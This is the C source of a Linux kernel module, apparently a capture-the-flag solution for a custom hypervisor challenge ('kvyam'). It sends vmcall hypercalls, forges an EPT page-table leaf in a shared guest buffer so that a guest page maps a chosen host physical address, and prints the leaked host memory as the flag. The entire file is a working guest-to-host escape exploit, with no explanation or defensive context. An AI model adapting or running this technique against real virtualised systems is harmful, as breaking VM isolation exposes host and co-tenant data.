#include <linux/init.h>
#include <linux/io.h>
#include <linux/kernel.h>
#include <linux/mm.h>
#include <linux/module.h>

#define KVYAM_HC_BASE		0x4B560000UL
#define KVYAM_HC_RESET_SCRATCH	(KVYAM_HC_BASE + 2)
#define KVYAM_HC_ALLOC_BUFFER	(KVYAM_HC_BASE + 3)

#define KVYAM_SCRATCH_GPA	0x1000000000ULL
#define KVYAM_BUFFER_GPA	0x1000200000ULL
#define KVYAM_FLAG_PHYS		0x20000000ULL
#define KVYAM_EPT_LEAF_FLAGS	0x37ULL

static noinline long kvyam_hc(unsigned long nr)
{
	register unsigned long rax asm("rax") = nr;

	asm volatile(".byte 0x0f,0x01,0xc1" : "+a"(rax) :: "memory");

	return (long)rax;
}

static int __init kvyam_solve_init(void)
{
	void *buf, *scr;
	long ret;

	pr_emerg("kvyam_solve: start\n");

	ret = kvyam_hc(KVYAM_HC_RESET_SCRATCH);
	pr_emerg("kvyam_solve: RESET ret=%ld\n", ret);
	if (ret)
		return 0;

	ret = kvyam_hc(KVYAM_HC_ALLOC_BUFFER);
	pr_emerg("kvyam_solve: ALLOC ret=%ld\n", ret);
	if (ret)
		return 0;

	buf = memremap(KVYAM_BUFFER_GPA, PAGE_SIZE, MEMREMAP_WB);
	scr = memremap(KVYAM_SCRATCH_GPA, PAGE_SIZE, MEMREMAP_WB);
	if (!buf || !scr) {
		pr_err("kvyam_solve: memremap failed (buf=%p scr=%p)\n",
		       buf, scr);
		return -ENOMEM;
	}

	
	((u64 *)buf)[0] = KVYAM_FLAG_PHYS | KVYAM_EPT_LEAF_FLAGS;
	wmb();

	pr_emerg("kvyam_solve: scratch='%.64s'\n", (char *)scr);

	return 0;
}

static void __exit kvyam_solve_exit(void)
{
}

module_init(kvyam_solve_init);
module_exit(kvyam_solve_exit);
